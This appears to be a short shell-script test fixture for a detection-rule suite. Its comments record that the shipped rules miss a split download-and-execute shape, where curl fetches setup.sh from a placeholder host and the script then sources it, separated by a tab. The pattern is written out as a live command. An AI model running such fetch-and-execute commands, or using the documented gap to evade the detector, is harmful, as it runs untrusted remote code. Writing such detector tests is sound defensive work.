#!/bin/sh
# Download, then `source` separated from the name by a tab — the G59
# swap shape TP8. The G59 section 4 branch would fire
# code.split_download_and_execute_candidate here; the shipped rules
# do not cover `source`/`.` execution, so this is a documented
# mismatch (the G59 residual).
set -eu
curl -o setup.sh https://example.invalid/setup.sh
source	setup.sh
